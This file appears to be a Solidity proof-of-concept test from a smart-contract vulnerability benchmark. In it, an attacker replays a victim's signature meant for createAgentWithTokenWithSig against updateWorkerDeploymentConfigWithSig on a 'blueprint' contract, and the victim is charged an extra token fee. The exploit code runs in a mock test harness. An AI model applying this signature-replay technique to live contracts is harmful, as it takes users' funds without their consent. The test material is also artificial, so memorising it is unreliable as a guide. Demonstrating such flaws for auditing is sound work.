// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_268_L05_r1 is ExhibitHarness {
    address alice;
    address bob;
    uint256 constant PK = 0xA11CE;
    string constant SERVER = "app.crestal.network";
    string constant PROPOSAL = "base64ProposalData";
    uint256 constant COST = 100e18;

    function _setup() private {
        alice = vm.addr(PK);
        bob = address(0xB0B);
        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);

        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _setup();

        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, PROPOSAL, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Bob uses Alice's signature intended for createAgentWithTokenWithSig
        vm.prank(bob);
        blueprint.createAgentWithTokenWithSig(projectId, PROPOSAL, workerAddress, SERVER, address(mockToken), sig);

        bytes32 requestID = blueprint.getLatestDeploymentRequestID(alice);
        uint256 balBefore = mockToken.balanceOf(alice);

        // Bob replays the same signature in updateWorkerDeploymentConfigWithSig
        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, requestID, PROPOSAL, sig);

        uint256 balAfter = mockToken.balanceOf(alice);
        assertEq(balBefore - balAfter, COST, "update fee not charged via confused signature");
    }
}
